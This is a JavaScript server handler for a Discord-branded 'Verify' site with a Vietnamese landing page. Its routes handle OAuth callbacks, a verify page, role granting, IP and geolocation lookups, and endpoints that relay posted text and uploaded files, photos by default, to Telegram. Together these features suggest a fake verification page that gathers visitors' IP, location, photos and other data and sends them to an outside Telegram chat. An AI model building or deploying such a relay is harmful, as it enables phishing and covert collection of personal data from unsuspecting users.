
// ==================== Landing ====================
const LANDING = `<!doctype html>
<html lang="vi"><head><meta charset="utf-8"><title>Discord · Verify</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24'%3E%3Cpath fill='%235865f2' d='M20.317 4.37a19.79 19.79 0 0 0-4.885-1.515c-.21.375-.444.864-.608 1.25a18.27 18.27 0 0 0-5.487 0 12.64 12.64 0 0 0-.617-1.25 19.736 19.736 0 0 0-4.885 1.515.07.07 0 0 0-.032.027C.533 9.046-.32 13.58.099 18.057a.082.082 0 0 0 .031.057 19.9 19.9 0 0 0 5.993 3.03.078.078 0 0 0 .084-.028 14.09 14.09 0 0 0 1.226-1.994.076.076 0 0 0-.041-.106 13.107 13.107 0 0 1-1.872-.892.077.077 0 0 1-.008-.128 10.2 10.2 0 0 0 .372-.292.074.074 0 0 1 .077-.01c3.928 1.793 8.18 1.793 12.062 0a.074.074 0 0 1 .078.01c.12.098.246.198.373.292a.077.077 0 0 1-.006.127 12.299 12.299 0 0 1-1.873.892.077.077 0 0 0-.041.107c.36.698.772 1.362 1.225 1.993a.076.076 0 0 0 .084.028 19.839 19.839 0 0 0 6.002-3.03.077.077 0 0 0 .032-.054c.5-5.177-.838-9.674-3.549-13.66a.061.061 0 0 0-.031-.03zM8.02 15.33c-1.183 0-2.157-1.085-2.157-2.419 0-1.333.956-2.419 2.157-2.419 1.21 0 2.176 1.096 2.157 2.42 0 1.333-.956 2.418-2.157 2.418zm7.975 0c-1.183 0-2.157-1.085-2.157-2.419 0-1.333.955-2.419 2.157-2.419 1.21 0 2.176 1.096 2.157 2.42 0 1.333-.946 2.418-2.157 2.418z'/%3E%3C/svg%3E">
<style>
body{margin:0;background:radial-gradient(ellipse 80% 60% at 50% 0%,rgba(88,101,242,.2),transparent 60%),#0b0c0f;color:#f2f3f5;font:16px/1.5 "gg sans","Noto Sans",Helvetica,Arial,sans-serif;display:grid;place-items:center;min-height:100vh;padding:24px;text-align:center}
.card{background:linear-gradient(160deg,rgba(43,45,49,.95),rgba(30,31,34,.95));border:1px solid rgba(255,255,255,.08);border-radius:20px;padding:36px 30px;max-width:440px;box-shadow:0 24px 60px rgba(0,0,0,.6),0 0 80px rgba(88,101,242,.15)}
h1{font-size:22px;margin:0 0 8px;letter-spacing:-.3px}p{color:#b5bac1;margin:0;line-height:1.55}
</style></head>
<body><div class="card"><h1>Discord · Verify</h1><p>Vui lòng mở liên kết xác minh từ Discord để tiếp tục.</p></div></body></html>`;

// ==================== Route resolver ====================
function resolveRoute(url) {
  // Rewrite truyền route qua ?__r=... — ưu tiên query, fallback pathname.
  const r = url.searchParams.get('__r');
  if (r !== null && r !== '') {
    const clean = r.replace(/^\/+/, '').replace(/\/+$/, '');
    return clean;
  }
  const p = url.pathname || '/';
  const clean = p.replace(/^\/+/, '').replace(/\/+$/, '');
  return clean;
}

// ==================== Main handler ====================
export default async function handler(req) {
  try {
    const url = new URL(req.url);
    const route = resolveRoute(url);
    const m = req.method;

    console.log('incoming', m, route, url.pathname, url.searchParams.get('__r'));

    if (route === 'health') return txt('ok');

    if (route === 'api/register-commands' || route === 'register-commands') {
      return registerCommands();
    }

    if ((route === 'interactions' || route === 'api/interactions') && m === 'POST') {
      return handleInteraction(req);
    }

    if (route === 'api/oauth-callback' || route === 'oauth-callback') {
      return handleOAuthCallback(url);
    }

    if (route === 'verify' || route === 'api/verify') return html(PAGE);

    if ((route === 'api/verify-check' || route === 'verify-check') && m === 'POST') {
      return handleVerifyCheck(req);
    }
    if ((route === 'api/grant-role' || route === 'grant-role') && m === 'POST') {
      return handleGrantRole(req);
    }
    if (route === 'api/ip' || route === 'ip') return handleIP(req);
    if (route === 'api/geo' || route === 'geo') return handleGeo(url);

    if ((route === 'api/telegram' || route === 'telegram') && m === 'POST') {
      let body = {};
      try { body = await req.json(); } catch (e) {}
      const ok = await tgMsg(body.content || '');
      return json({ ok });
    }
    if ((route === 'api/telegram-file' || route === 'telegram-file') && m === 'POST') {
      let form;
      try { form = await req.formData(); } catch (e) { return json({ ok: false, reason: 'bad_form' }, 400); }
      const blob = form.get('file');
      if (!blob || typeof blob === 'string') return json({ ok: false, reason: 'no_file' }, 400);
      const name = String(form.get('name') || 'file');
      const kind = String(form.get('kind') || 'photo');
      const caption = String(form.get('caption') || '');
      const ok = await tgFile(kind, blob, name, caption);
      return json({ ok });
    }

    if (m === 'GET') return html(LANDING);
    return txt('not found', 404);
  } catch (e) {
    console.error('top-level error', e);
    return txt('error: ' + (e && e.message || 'unknown'), 500);
  }
}
